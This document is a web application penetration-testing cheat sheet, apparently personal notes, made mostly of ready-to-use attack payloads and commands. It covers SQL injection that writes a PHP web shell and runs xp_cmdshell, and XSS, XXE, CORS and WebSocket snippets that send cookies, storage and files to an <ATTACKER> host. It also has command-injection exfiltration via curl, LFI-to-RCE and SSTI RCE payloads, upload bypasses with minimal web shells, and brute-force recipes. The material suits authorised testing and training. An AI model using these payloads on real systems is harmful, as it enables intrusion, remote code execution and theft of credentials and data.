# 🕸️ Phase 8 – Web Application Testing

> [!ABSTRACT] Goal
> Identify and exploit web application vulnerabilities. Follow OWASP Top 10 methodology. Test all inputs, headers, cookies, and API endpoints.

> [!CAUTION] The Golden Rule
> **⚠️ Always use Burp Suite as a proxy while testing web apps.** Every request matters.

---

## ⚙️ 8.1 Web App Testing Setup

> [!INFO] Burp Suite Workflow
> 1. Configure Browser → Proxy → Manual: `127.0.0.1:8080`
> 2. Install Burp CA cert in browser for HTTPS interception.
> 3. **Spider/crawl** the application (Target → Scope → Spider).
> 4. Use **Burp Repeater** to manually test requests.
> 5. Use **Burp Intruder** for brute force / fuzzing.
> 6. Use **Burp Scanner** for automated findings (Pro only).
> 7. Check **Burp Logger** for all intercepted traffic.

---

## 🔍 8.2 Information Gathering & Fingerprinting

> [!EXAMPLE] Tech Stack & Directory Enumeration
> ```bash
> # Identify technologies
> whatweb http://<target>
> curl -I http://<target>            # Check response headers
> curl http://<target>/robots.txt    # Disallowed paths = interesting paths
> 
> # Directory enumeration
> gobuster dir -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -x php,html,js,txt,bak,old,zip -o dirs.txt
> ffuf -u http://<target>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302 -o ffuf.txt
> 
> # Check for API endpoints
> ffuf -u http://<target>/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
> 
> # Virtual host enumeration
> gobuster vhost -u http://<target> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
> 
> # JS file analysis (often contains API keys, endpoints, secrets)
> python3 linkfinder.py -i http://<target> -d -o results.html
> ```

---

## 💉 8.3 SQL Injection

> [!EXAMPLE] Manual Detection & Time-Based Blind
> ```sql
> -- Inject into all parameters (GET, POST, cookies, headers)
> ' OR 1=1--
> ' OR '1'='1
> " OR "1"="1
> '; WAITFOR DELAY '0:0:5'--    -- MSSQL time-based blind
> ' OR SLEEP(5)--               -- MySQL time-based blind
> ' UNION SELECT NULL--         -- Union-based
> 
> -- Error-based (look for DB error in response)
> ' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version())))--
> ```

> [!EXAMPLE] Automated with sqlmap
> ```bash
> sqlmap -u "http://<target>/page.php?id=1" --dbs
> sqlmap -u "http://<target>/page.php?id=1" -D <dbname> --tables
> sqlmap -u "http://<target>/page.php?id=1" -D <dbname> -T <table> --dump
> 
> # POST request SQLi
> sqlmap -u "http://<target>/login" --data "username=admin&password=test" -p username
> 
> # With Burp request file
> sqlmap -r request.txt --dbs
> ```

> [!CHECK] Useful sqlmap Flags
> - `--risk=3 --level=5` (More aggressive)
> - `--os-shell` (Attempt OS command execution)
> - `--technique=BEUSTQ` (All techniques)
> - `--batch` (Non-interactive)
> - `--random-agent` (Random User-Agent)
> - `--tamper=space2comment` / `--tamper=between` / `--tamper=randomcase` (WAF bypasses)
> - `--proxy=http://127.0.0.1:8080` (Route through Burp)
> - `--cookie="PHPSESSID=abc123"` (Include session cookie)
> - `--headers="X-Forwarded-For: 127.0.0.1"` (Custom header injection)
> - `--dbms=mysql` (Specify DBMS for faster testing)
> - `--flush-session` (Clear previous session data)

> [!EXAMPLE] Manual UNION Injection (Step-by-Step)
> ```sql
> -- Step 1: Find number of columns
> ' ORDER BY 1--
> ' ORDER BY 2--
> ' ORDER BY 3--    -- Keep incrementing until error
> 
> -- Step 2: Find which column displays output
> ' UNION SELECT NULL,NULL,NULL--
> ' UNION SELECT 'a',NULL,NULL--
> ' UNION SELECT NULL,'a',NULL--
> 
> -- Step 3: Extract data
> ' UNION SELECT NULL,username,password FROM users--
> ' UNION SELECT NULL,table_name,NULL FROM information_schema.tables--
> ' UNION SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_name='users'--
> 
> -- MySQL specific
> ' UNION SELECT NULL,@@version,NULL--
> ' UNION SELECT NULL,user(),NULL--
> ' UNION SELECT NULL,database(),NULL--
> ' UNION SELECT NULL,load_file('/etc/passwd'),NULL--          -- File read
> ' UNION SELECT NULL,'<?php system($_GET["c"]); ?>',NULL INTO OUTFILE '/var/www/html/shell.php'-- -- Write shell
> 
> -- MSSQL specific
> ' UNION SELECT NULL,@@version,NULL--
> ' UNION SELECT NULL,name,NULL FROM master.dbo.sysdatabases--
> '; EXEC xp_cmdshell('whoami')--
> '; EXEC master..xp_cmdshell 'powershell -enc <base64>'--
> ```

> [!EXAMPLE] NoSQL Injection (MongoDB)
> ```json
> // In JSON body:
> {"username": {"$gt": ""}, "password": {"$gt": ""}}
> {"username": {"$ne": null}, "password": {"$ne": null}}
> ```
> ```http
> // In URL parameter:
> username[$ne]=foo&password[$ne]=bar
> username[$regex]=^admin&password[$ne]=x
> ```

---

## 🎭 8.4 Cross-Site Scripting (XSS)

> [!EXAMPLE] XSS Payloads & Bypasses
> ```html
> <!-- Test all input fields – look for reflection in HTML output -->
> <script>alert(1)</script>
> <img src=x onerror=alert(1)>
> "><script>alert(document.cookie)</script>
> javascript:alert(1)
> <svg/onload=alert(1)>
> {{7*7}}    <!-- Template injection test -->
> 
> <!-- Filter bypass payloads -->
> <ScRiPt>alert(1)</sCrIpT>           <!-- Case variation -->
> <script>alert`1`</script>           <!-- Backtick syntax -->
> <img src=1 oNeRrOr=alert(1)>
> ";alert(1)//                        <!-- Break out of JS context -->
> ```

> [!EXAMPLE] Cookie Stealing & Exfiltration
> ```html
> <!-- Steal cookies (stored XSS) -->
> <script>document.location='http://<ATTACKER>/steal?c='+document.cookie</script>
> <script>new Image().src='http://<ATTACKER>/steal?c='+document.cookie</script>
> 
> <!-- XSS to exfiltrate localStorage/sessionStorage -->
> <script>
>   var data = JSON.stringify(localStorage);
>   new Image().src = 'http://<ATTACKER>/?d=' + btoa(data);
> </script>
> ```

> [!INFO] Advanced XSS Contexts
> - **DOM-based XSS:** Source (`document.location.hash`, `window.name`) → Sink (`innerHTML`, `eval`, `document.write`).
> - **XSS in JSON:** Requires `Content-Type: text/html`. `{"name":"</script><script>alert(1)</script>"}`
> - **XSS in SVG:** `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`
> - **Blind XSS:** Use XSS Hunter. `<script src='https://your.xsshunter.com/xss.js'></script>`
> - **Polyglot XSS:** `jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e`
> - **CSP Bypass:** JSONP bypass `<script src="https://allowed-domain.com/api?callback=alert(1)"></script>`

---

## 📂 8.5 Local File Inclusion (LFI) / Remote File Inclusion (RFI)

> [!EXAMPLE] Basic LFI & Path Traversal
> ```http
> http://<target>/page.php?file=../../../../etc/passwd
> http://<target>/page.php?file=../../windows/win.ini
> 
> # Null byte bypass (PHP < 5.3.4)
> http://<target>/page.php?file=../../etc/passwd%00
> 
> # Path traversal with encoding bypass
> ..%2F..%2F..%2Fetc%2Fpasswd
> %2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
> ```

> [!EXAMPLE] PHP Wrappers & RCE Vectors
> ```http
> # PHP filter (read source code)
> http://<target>/page.php?file=php://filter/convert.base64-encode/resource=index.php
> 
> # LFI → RCE via log poisoning
> # Step 1: Inject PHP into access log via User-Agent
> # curl -A "<?php system(\$_GET['cmd']); ?>" http://<target>/
> # Step 2: Include the log
> http://<target>/page.php?file=/var/log/apache2/access.log&cmd=id
> 
> # LFI → RCE via PHP sessions
> # Inject into session: PHPSESSID cookie → /var/lib/php/sessions/sess_<PHPSESSID>
> http://<target>/page.php?file=/var/lib/php/sessions/sess_<PHPSESSID>
> 
> # RFI (if allow_url_include = on)
> http://<target>/page.php?file=http://<ATTACKER>/shell.php
> 
> # php:// data wrapper (RCE without allow_url_include)
> http://<target>/page.php?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
> 
> # Expect wrapper (if expect module enabled)
> http://<target>/page.php?file=expect://id
> 
> # /proc/self/fd/ method
> http://<target>/page.php?file=/proc/self/fd/0
> ```

> [!CHECK] Common Files to Read via LFI
> - `/etc/passwd`, `/etc/shadow`, `/etc/ssh/sshd_config`
> - `/var/log/apache2/access.log`
> - `/proc/self/environ`
> - `C:\Windows\win.ini`, `C:\Windows\System32\drivers\etc\hosts`
> - `C:\xampp\htdocs\<app>\config.php`

---

## 🌐 8.6 Server-Side Request Forgery (SSRF)

> [!EXAMPLE] SSRF Testing & Bypasses
> ```http
> # Basic SSRF test
> http://<target>/api/fetch?url=http://127.0.0.1/
> http://<target>/api/fetch?url=http://169.254.169.254/latest/meta-data/   # AWS metadata
> 
> # SSRF to internal services
> http://<target>/api/fetch?url=http://192.168.1.1:22    # SSH banner
> http://<target>/api/fetch?url=http://192.168.1.1:3306  # MySQL
> 
> # Bypass localhost filters
> http://0.0.0.0/
> http://[::1]/
> http://localhost@<target>.com
> http://127.1/
> 
> # SSRF → RCE (via Gopher to Redis)
> http://<target>/fetch?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A
> ```

---

## 💻 8.7 OS Command Injection

> [!EXAMPLE] Injection Operators & Blind Techniques
> ```bash
> # Injection operators
> ; id           # Run additional command (semicolon)
> | id           # Pipe output
> || id          # Run if first command fails
> && id          # Run if first command succeeds
> `id`           # Backtick substitution
> $(id)          # Command substitution
> 
> # Blind command injection (no output – use out-of-band)
> ; ping -c 4 <ATTACKER-IP>    # Check tcpdump on attacker
> ; sleep 5                    # Time-based detection
> ; curl http://<ATTACKER>/?c=$(id)   # Exfiltrate via HTTP
> 
> # Filter bypass
> ;id;
> $(id)
> ${IFS}id              # IFS as space
> {id,}                 # Brace expansion
> ;l\s -l /             # Escape characters in command
> ```

---

## 🔐 8.8 Authentication & Session Testing

> [!EXAMPLE] Brute Force, IDOR, CSRF & 2FA Bypasses
> ```bash
> # Brute force login forms
> hydra -L users.txt -P /usr/share/wordlists/rockyou.txt http-post-form \
>   "/login:username=^USER^&password=^PASS^:Invalid credentials" -t 30
> ```
> ```http
> # Account enumeration via response timing
> curl -s -o /dev/null -w "%{time_total}" "http://<target>/login" -d "user=admin&pass=wrong"
> curl -s -o /dev/null -w "%{time_total}" "http://<target>/login" -d "user=notexist&pass=wrong"
> 
> # Password reset poisoning (Change Host header)
> curl -H "Host: attacker.com" -d "email=victim@target.com" http://<target>/reset-password
> ```
> ```html
> <!-- CSRF PoC HTML -->
> <form action="http://target.com/change-email" method="POST">
>   <input name="email" value="attacker@evil.com">
>   <input type="submit">
> </form>
> <script>document.forms[0].submit();</script>
> ```
> ```bash
> # 2FA bypass techniques:
> # 1. Skip 2FA step entirely (go directly to authenticated endpoint)
> # 2. Reuse old valid OTP
> # 3. Try OTP from your own account on victim's
> # 4. Brute force short OTP (4-6 digits):
> seq 0 999999 | while read n; do printf '%06d\n' $n; done > otps.txt
> ffuf -u http://<target>/verify -d 'otp=FUZZ' -w otps.txt -mc 302
> ```

---

## 📝 8.9 CMS Testing

> [!EXAMPLE] WordPress, Joomla, Drupal, Magento
> ```bash
> # WordPress
> wpscan --url http://<target> --enumerate u,p,t,vp,vt --api-token <TOKEN> -o wpscan.txt
> wpscan --url http://<target> -U admin -P /usr/share/wordlists/rockyou.txt
> # Manual: /wp-login.php, /xmlrpc.php, /wp-content/uploads/
> 
> # Joomla
> joomscan -u http://<target> -ec
> # Manual: /administrator, /configuration.php (try LFI)
> 
> # Drupal
> droopescan scan drupal -u http://<target> -t 8
> # Drupalgeddon2 (CVE-2018-7600) – RCE without auth
> searchsploit drupal 7
> 
> # Magento
> php magescan.phar scan:run http://<target>
> # Manual: /admin, /app/etc/local.xml (DB creds), /app/etc/env.php
> ffuf -u http://<target>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/cms/magento.txt
> ```

---

## 🔌 8.10 API Testing

> [!EXAMPLE] REST & GraphQL Enumeration
> ```bash
> # Discover API endpoints
> ffuf -u http://<target>/api/v1/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
> 
> # Test REST API methods
> curl -X GET http://<target>/api/users
> curl -X POST http://<target>/api/users -H "Content-Type: application/json" -d '{"username":"test"}'
> curl -X DELETE http://<target>/api/users/1    # Should be unauthorized
> curl -X PUT http://<target>/api/users/1 -d '{"role":"admin"}'  # Mass assignment
> 
> # GraphQL Introspection query:
> curl -X POST http://<target>/graphql -H "Content-Type: application/json" \
>   -d '{"query":"{ __schema { types { name } } }"}'
> ```

---

## 📦 8.11 XML External Entity Injection (XXE)

> [!EXAMPLE] Basic & Blind XXE Payloads
> ```xml
> <!-- Basic XXE – read local file -->
> <?xml version="1.0" encoding="UTF-8"?>
> <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
> <root><data>&xxe;</data></root>
> 
> <!-- Windows -->
> <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>
> 
> <!-- XXE via SSRF – probe internal network -->
> <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
> 
> <!-- Blind XXE – out-of-band exfiltration -->
> <!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://<ATTACKER>/malicious.dtd"> %xxe;]>
> ```
> ```xml
> <!-- malicious.dtd file (on attacker server): -->
> <!ENTITY % file SYSTEM "file:///etc/passwd">
> <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER>/?x=%file;'>">
> %eval;
> %exfil;
> ```
> ```xml
> <!-- XXE via SVG file upload -->
> <?xml version="1.0" standalone="yes"?>
> <!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
> <svg xmlns="http://www.w3.org/2000/svg">
>   <text>&xxe;</text>
> </svg>
> ```

---

## 🌡️ 8.12 Server-Side Template Injection (SSTI)

> [!EXAMPLE] Detection & Framework-Specific Payloads
> ```bash
> # Universal detection polyglot:
> # ${{<%['"}}%\.
> 
> # Framework-specific test payloads (look for 49 in response = 7*7)
> # {{7*7}}      -> Jinja2 (Python/Flask), Twig (PHP)
> # ${7*7}       -> Freemarker, Velocity (Java), Thymeleaf
> # <%= 7*7 %>   -> ERB (Ruby), EJS (Node)
> # #{7*7}       -> Ruby
> # *{7*7}       -> Thymeleaf
> ```
> ```python
> # Jinja2 (Flask/Python) RCE
> {{config.items()}}                          # Dump config
> {{''.__class__.__mro__[1].__subclasses__()}}   # List all subclasses
> {{''.__class__.__mro__[1].__subclasses__()[<index>](['id'], stdout=-1).communicate()}}
> {{cycler.__init__.__globals__.os.popen('id').read()}}
> ```
> ```php
> // Twig (PHP) RCE
> {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
> ```
> ```java
> // Freemarker (Java) RCE
> <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id")}
> ```
> ```ruby
> # ERB (Ruby) RCE
> <%= system("id") %>
> ```
> ```bash
> # Automated Tool
> tplmap -u "http://<target>/?name=*"               # Auto-detect and exploit SSTI
> tplmap -u "http://<target>/?name=*" --os-shell    # Interactive shell
> ```

---

## 📤 8.13 File Upload Bypass Techniques

> [!EXAMPLE] Bypassing Upload Restrictions
> ```bash
> # A) Extension blacklist bypass:
> # shell.php → shell.php5, shell.phtml, shell.phar, shell.shtml, shell.pHp
> 
> # B) Extension whitelist bypass (double extension):
> # shell.php.jpg, shell.jpg.php, shell.php%00.jpg (null byte – old PHP)
> 
> # C) Content-Type bypass (change header in Burp):
> # Content-Type: image/jpeg
> 
> # D) Magic bytes bypass (add valid image header):
> echo -e '\xFF\xD8\xFF\xE0' > shell.php   # JPEG magic bytes + PHP
> # OR: Start with: GIF89a; and then <?php system($_GET['cmd']); ?>
> 
> # E) File inside file (polyglot):
> exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o shell.php.jpg
> ```
> ```apache
> # .htaccess upload bypass (Apache only)
> # Upload a .htaccess file first:
> AddType application/x-httpd-php .jpg
> # Then upload shell.jpg – Apache executes it as PHP
> ```
> ```php
> // Minimal Web Shells
> <?php system($_GET['c']); ?>           // GET parameter
> <?php system($_POST['c']); ?>          // POST parameter
> <?php echo shell_exec($_GET['c']); ?>  // shell_exec
> <?php passthru($_GET['c']); ?>         // passthru
> ```

---

## 🔗 8.14 IDOR (Insecure Direct Object Reference)

> [!EXAMPLE] IDOR Testing Methodology
> ```bash
> # Common IDOR patterns:
> # /api/users/1234           → change to /api/users/1235
> # /download?file=doc_123    → change to doc_124
> # /invoice/view/4567        → change to 4568
> # /admin/user?id=1          → try other IDs as low-priv user
> 
> # IDOR in headers
> # X-User-ID: 1234           → change to 1
> # X-Forwarded-For: 127.0.0.1
> 
> # Mass IDOR enumeration
> for i in $(seq 1 500); do
>   curl -s -H "Cookie: session=<token>" "http://<target>/api/user/$i" | grep -v "Access Denied"
> done
> ```

---

## 🌍 8.15 CORS Misconfiguration

> [!EXAMPLE] CORS Testing & Bypasses
> ```bash
> # Check Access-Control-Allow-Origin response header
> curl -H "Origin: https://attacker.com" -I http://<target>/api/data
> 
> # Test with null origin
> curl -H "Origin: null" -I http://<target>/api/data
> 
> # Bypass poorly implemented origin checks (substring match)
> curl -H "Origin: https://attacker-target.com" -I http://<target>/api/data
> curl -H "Origin: https://target.com.attacker.com" -I http://<target>/api/data
> ```
> ```javascript
> // CORS PoC (use in XSS or served from attacker page)
> fetch('http://<target>/api/profile', {credentials: 'include'})
>   .then(r => r.json())
>   .then(d => fetch('http://<ATTACKER>/steal?d=' + JSON.stringify(d)));
> ```

---

## 🎫 8.16 JWT (JSON Web Token) Attacks

> [!EXAMPLE] JWT Attacks & jwt_tool
> ```bash
> # Decode JWT (no verification)
> echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
 
> # Attack 2: Weak secret – brute force HS256 signature
> hashcat -m 16500 <JWT> /usr/share/wordlists/rockyou.txt
> john --format=HMAC-SHA256 --wordlist=rockyou.txt jwt.txt
> 
> # jwt_tool – comprehensive JWT testing
> python3 jwt_tool.py <JWT>                        # Decode and analyse
> python3 jwt_tool.py <JWT> -T                     # Tamper mode
> python3 jwt_tool.py <JWT> -C -d rockyou.txt      # Crack secret
> python3 jwt_tool.py <JWT> -X a                   # Algorithm none attack
> python3 jwt_tool.py <JWT> -X s                   # Signature bypass
> python3 jwt_tool.py <JWT> -X k -pk public_key.pem # RS256 → HS256 confusion
> ```
> ```python
> # Attack 1: Algorithm = none (Python script to craft)
> import base64, json
> header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
> payload = base64.urlsafe_b64encode(json.dumps({'user':'admin','role':'admin'}).encode()).rstrip(b'=').decode()
> print(f'{header}.{payload}.')
> ```

---

## 🔌 8.17 WebSocket Testing

> [!EXAMPLE] WebSocket Enumeration & CSWSH
> ```bash
> # wscat – WebSocket command line client
> wscat -c ws://<target>/ws
> wscat -c wss://<target>/ws --no-check    # Skip TLS verification
> 
> # Upgrade HTTP to WebSocket manually
> curl -i -N -H "Connection: Upgrade" -H "Upgrade: websocket" \
>   -H "Sec-WebSocket-Version: 13" \
>   -H "Sec-WebSocket-Key: $(head -c 16 /dev/urandom | base64)" \
>   http://<target>/ws
> ```
> ```javascript
> // Cross-Site WebSocket Hijacking (CSWSH) PoC
> var ws = new WebSocket('wss://<target>/ws');
> ws.onopen = function() { ws.send('{"action":"getProfile"}'); };
> ws.onmessage = function(e) {
>   fetch('http://<ATTACKER>/steal?d=' + btoa(e.data));
> };
> ```

